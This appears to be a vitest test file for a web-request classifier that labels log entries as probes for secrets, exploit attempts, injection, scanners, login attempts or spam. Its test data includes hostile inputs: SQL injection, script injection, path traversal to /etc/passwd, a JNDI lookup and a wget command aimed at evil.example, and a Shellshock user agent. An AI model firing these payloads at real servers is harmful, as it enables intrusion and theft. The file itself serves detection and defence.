import { describe, expect, it } from "vitest";
import { isBot, kindOf, type Kind } from "./classify";
import { MAKER_NIGHT, SPARK } from "./sites";

const FIREFOX = "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0";
const kind = (uri: string, more: Partial<Parameters<typeof kindOf>[0]> = {}) =>
  kindOf({ site: SPARK, method: "GET", uri, status: 404, userAgent: FIREFOX, ...more });

describe("kindOf", () => {
  it.each<[Kind, string]>([
    ["secrets", "/.env"],
    ["secrets", "/api/.env.production"],
    ["secrets", "/.git/config"],
    ["secrets", "/%2eenv"],
    ["secrets", "/%252egit/HEAD"],
    ["secrets", "/backup.sql"],
    ["secrets", "/site.tar.gz"],
    ["secrets", "/wp-config.php.bak"],
    ["exploits", "/wp-login.php"],
    ["exploits", "//xmlrpc.php?rsd"],
    ["exploits", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"],
    ["exploits", "/actuator/health"],
    ["exploits", "/+CSCOE+/logon.html"],
    ["exploits", "/admin"],
    ["injection", "/?id=1%27%20OR%201=1"],
    ["injection", "/?id=1+UNION+ALL+SELECT+1,2"],
    ["injection", "/?q=%3Cscript%3Ealert(1)%3C/script%3E"],
    ["injection", "/static/../../../../etc/passwd"],
    ["injection", "/%2e%2e/%2e%2e/etc/hosts"],
    ["injection", "/?x=${jndi:ldap://evil.example/a}"],
    ["injection", "/setup?cmd=;wget%20http://evil.example/x"],
  ])("%s: %s", (expected, uri) => expect(kind(uri)).toBe(expected));

  it.each([
    "/",
    "/workshops/how-to-home-server/docker-compose",
    "/workshops/how-to-home-server/backup",
    "/.well-known/security.txt",
    "/_astro/index.B7x_9.css",
    "/favicon.ico",
    "/?utm_source=insta&amp;cat=1",
    "/blog/what-we-select-from-the-parts-bin",
  ])("ordinary: %s", (uri) => expect(kind(uri, { status: 200 })).toBeNull());

  it("finds code in the browser's name, but not in a language", () => {
    expect(kind("/", { userAgent: "() { :; }; /bin/bash -c x" })).toBe("injection");
    expect(kind("/", { userAgent: "Mozilla/5.0 (Linux; U; Android 9; id-ID; sh x)" })).toBeNull();
    expect(kind("/", { userAgent: "sqlmap/1.8" })).toBe("scanner");
  });

  it("knows Maker Night's admin and our own form", () => {
    const makerNight = { site: MAKER_NIGHT, status: 200 };
    expect(kind("/admin/shop/item/", makerNight)).toBeNull();
    expect(kind("/admin/login/", makerNight)).toBeNull();
    expect(kind("/admin/login/", { ...makerNight, method: "POST" })).toBe("login");
    expect(kind("/api/messages", { method: "POST", status: 201 })).toBeNull();
    expect(kind("/api/messages", { method: "POST", status: 429 })).toBe("spam");
  });

  it("takes an odd method for an attempt", () => {
    expect(kind("/", { method: "PROPFIND" })).toBe("exploits");
  });

  it("stays quick on long nonsense", () => {
    const started = performance.now();
    for (const part of ["union ", "select ", "'", "../", ";", "%25", "${", "/", "("])
      kind(`/?${part.repeat(1000)}`);
    expect(performance.now() - started).toBeLessThan(200);
  });
});

it("tells bots from people", () => {
  expect(isBot("Mozilla/5.0 (compatible; Googlebot/2.1)")).toBe(true);
  expect(isBot("curl/8.9.1")).toBe(true);
  expect(isBot("")).toBe(true);
  expect(isBot(FIREFOX)).toBe(false);
});
